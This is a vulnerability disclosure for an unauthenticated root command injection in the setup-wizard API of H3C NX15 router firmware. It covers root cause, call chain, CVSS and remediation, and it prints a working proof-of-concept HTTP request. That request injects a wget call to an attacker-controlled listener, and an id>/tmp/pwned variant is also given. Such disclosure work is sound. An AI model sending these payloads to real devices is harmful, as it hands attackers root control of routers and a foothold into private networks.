# [CVE-TBD] H3C NX15 V100R017 Unauthenticated OS Command Injection (CWE-78)

## VulDB Submission Fields

- Vendor: H3C
- Product: NX15
- Version or Commit: V100R017
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A command injection vulnerability was discovered in H3C NX15 firmware vV100R017. The setup-wizard handler of the FastCGI backend /www/api is reachable without authentication because main() dispatches the /wizard prefix before FCGI_UserAuth(), and /wizard/config parses the JSON request body and serializes user-controlled fields into the arguments of system("/usr/bin/wizardconfig.sh <wan> <lan> <wifi> <password> <sync> &"). Each argument is wrapped in single quotes with snprintf("'%s'"), but json-c never escapes single quotes, and the only pre-processing (FCGI_Skip_Space) merely strips whitespace bytes, so a single quote inside the devPassword field breaks out of the quoted argument and the remainder is executed as root. Reproduction: POST /api/wizard/config with the 269-byte JSON body shown in poc-request.txt, whose devPassword value is x';wget${IFS}http://<attacker>:8080/p;# (shell whitespace is supplied by ${IFS} because whitespace bytes are stripped), and the device issues an HTTP request to the attacker's listener as root, proving command execution. The wizard is enabled by default (/etc/config/system has factory_state '1'), no credentials or session token are needed, and the FastCGI process runs as root, so the injected command executes with full privileges. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

# Unauthenticated command injection in the setup wizard (/wizard/config) of the H3C NX15 web API

## Summary

The initial-setup wizard of the H3C NX15 web interface is available before any login, by design.
Its `/wizard/config` step collects the WAN, LAN and Wi-Fi configuration as a JSON object and turns
it into the command line of a helper shell script. The JSON text is embedded in single quotes but
json-c does not escape single quotes, and no character filtering is applied, so an attacker can
terminate the quoted argument from inside a JSON string value and execute arbitrary shell commands
as root.

## Affected Product and Firmware

- Vendor: H3C (New H3C Magic)
- Product: NX15
- Firmware: **V100R017**, image tag `NX15V100R017`, UI build 2025-04-23, image SHA-256
  `58e6e95653eb56baa4e382c0ea3eb7e2cc4f6d065aa7b23700698654cf729c53`.
- `www/api` (FastCGI application) SHA-256
  `8d6d9c41614b380a6c95921dccaf1de2f9f48a77d7aefe221268c1531e0ad911`.
- `usr/bin/wizardconfig.sh` is invoked by the vulnerable `system()` call.
- Vendor version status: the H3C consumer download portal for this model
  (`https://www.h3c.com/cn/Service/Document_Software/Software_Download/Consume_product/Catalog/H3C_N/NX15/`)
  currently lists **H3C NX15V100R017L04** as the available firmware, i.e. V100R017 is the current
  release line for the NX15; the L04 build was not tested (image build used here is from 2025).
- Tested in an emulated environment only (QEMU user-mode, MIPS32 little-endian); no physical
  device was used. Other firmware versions were not tested.

## Vulnerability Details and Root Cause

Request dispatch in `main()` sends every `PATH_INFO` starting with `/wizard` to
`FCGI_WizardProcess()` before any authentication:

```c
if (!strncmp(path_info, "/wizard", 7)) { FCGI_WizardProcess(path_info); ... }   /* no auth */
```

`FCGI_WizardProcess()` reads `CONTENT_LENGTH`, allocates a body buffer and dispatches prefix
`/wizard/config` to `FCGI_Config()` -> `FCGI_Config_Set()` (internal symbol at 0x40bae8). After
`json_tokener_parse(body)` the handler copies the user parameters into stack buffers, checks only
length upper bounds, and serializes several of them with:

```c
snprintf(arg, sizeof(arg), "'%s'", json_object_to_json_string(user_object));
...
snprintf(cmd, 2561, "/usr/bin/wizardconfig.sh %s %s %s %s %s &",
         wan_arg, lan_arg, wifi_arg, passwd_arg, sync_arg);
system(cmd);                        /* root shell */
```

`json_object_to_json_string()` escapes `"` and `\` and control characters but not the single quote
`0x27`, therefore a `'` inside a JSON string breaks out of the `'...'` quoting. The only
modification applied to the argument strings is `FCGI_Skip_Space()`, which deletes the whitespace
bytes `0x20 0x09 0x0a 0x0b 0x0c 0x0d`; shell word separators can be produced at run time with
`${IFS}` because `$` is not filtered on this path. There is no JSON-level or character-level
check beyond the length limits, and the helper `system()` runs as root (lighttpd does not drop
privileges: `server.username` is commented out in `/etc/lighttpd/lighttpd.conf`).

The same code path is gated by `factory_state`; the shipped configuration contains
`option factory_state '1'` (`/etc/config/system`), which is exactly the state in which the wizard
handler continues, so a device in its default state is vulnerable. After a successful setup the
wizard may be re-entered only within its documented window, but the command construction itself is
unauthenticated and the state check is not an authentication check.

## Vulnerable Component / Function / Call Chain

| Program | Function | Address | Role |
|---|---|---|---|
| `www/api` | `main` | 0x401d30 | `/wizard` prefix dispatched before auth |
| `www/api` | `FCGI_WizardProcess` | 0x4047b8 | body read, path dispatch |
| `www/api` | `FCGI_Config` | 0x40d69c | checks `factory_state` |
| `www/api` | `FCGI_Config_Set` | 0x40bae8 | JSON parsing, quoting, `system()` |
| `www/api` | `system` (libc) | - | executes the composed command as root |

## Authentication Requirements and Attack Conditions

- No credentials, session or `HTTP_AUTHENTICATION` header are required; `/wizard` is handled
  before `FCGI_UserAuth()`.
- The device must be in the default (unconfigured) `factory_state` for the handler to proceed.
  That is the state of a factory-fresh or factory-reset router; the attacker reaches the same
  LAN-side web interface on TCP/80.
- Payload constraints: body must be valid JSON; the injected string cannot contain whitespace
  bytes (use `${IFS}`); a `'` is required to escape the quoting.

## Proof of Concept and Reproduction

Raw HTTP request (269-byte body, no authentication):

```
POST /api/wizard/config HTTP/1.1
Host: <router>
Content-Type: application/json
Content-Length: 269
Connection: close

{"wanConfig":{"workMode":"dhcp","intf":"WAN1"},"lanConfig":{"ip":"192.168.1.1","submask":"255.255.255.0"},"wirelessConfig":{"ssid":"H3C_TEST","ssid5g":"H3C_TEST_5G","key":"12345678"},"wirelessPasswdSync":"false","devPassword":"x';wget${IFS}http://192.168.1.2:8080/p;#"}
```

Attacker side: `python3 -m http.server 8080` on 192.168.1.2. Expected result: the router requests
`GET /p HTTP/1.1` from the listener, i.e. the injected `wget` ran as root. The HTTP response from
the router is the normal success JSON
`{"code":0,"message":"Success","data":{"recommendIp":"192.168.124.1","recommendMask":"255.255.255.0"}}`.

A blind but local alternative that needs no listener is
`devPassword = x';id>/tmp/pwned;#` (247-byte body): `/tmp/pwned` then contains
`uid=0(root) gid=0(root) groups=0(root)`.

Normal-input comparison: the same request with `"devPassword":"Setup123"` produces no outbound
connection and just performs the (failing) wizard setup attempt.

## Observed Results and Evidence

- With the 274-byte variant pointing `wget` at a local listener, the listener logged
  `"GET /pwnproof HTTP/1.1" 404` - the command was executed by the device as root.
- With the `id>/tmp/pwned` variant, `/tmp/pwned` was created on the emulated device containing
  `uid=0(root) gid=0(root) groups=0(root)`.
- The response was HTTP 200 with `{"code":0,"message":"Success",...}` in both cases.
- Before the request `/tmp/pwned` did not exist.

## Security Impact

An unauthenticated attacker on the LAN can execute arbitrary shell commands as root. This allows
complete control of the device (change configuration and Wi-Fi keys, add persistent backdoors,
read credentials stored on flash) and can be used as a foothold to attack the internal network.

## CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command
  Injection')
- Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8)

## Related CVEs / Novelty Analysis

No public advisory, CVE or PoC is known for the `/api/wizard/config` handler of the H3C NX15. The
JSON-to-shell construction in `FCGI_Config_Set()` (the `/usr/bin/wizardconfig.sh` invocation) is a
separate code path from the previously reported wizard command injections.

Related prior work to distinguish from: CVE-2025-2729 (`/api/wizard/networkSetup`),
CVE-2025-2730 (`/api/wizard/getssidname`), CVE-2025-2731 (`/api/wizard/getDualbandSync`),
CVE-2025-2732 (`/api/wizard/getWifiNeighbour`), CVE-2025-3539..3546 (`getBasicInfo`,
`getCapability`, `getSpecs`, `getsyncpppoecfg`, `setsyncpppoecfg`, `getCapabilityWeb`,
`setLanguage`, `getLanguage`), all fixed in NX15V100R014L01, and CVE-2026-18810
(`/api/wizard/networkSetup`, missing authentication). None of them covers `/api/wizard/config`,
whose `devPassword` parameter reaches the `/usr/bin/wizardconfig.sh` `system()` call through the
JSON serializer; the tested firmware is V100R017.

## Suggested Remediation

- Do not build shell command lines from request data; call the helper through `exec*()` with a
  fixed argument vector, or implement the setup in-process.
- If a shell must be used, escape the values for single-quoted shell context (e.g. replace `'` with
  `'\''`) instead of merely wrapping them in quotes, and apply a strict allow-list.
- Run the web/FastCGI process as an unprivileged user.

## Disclosure Status

- Reported to the vendor: yes (team-coordinated disclosure).
- Public: no.
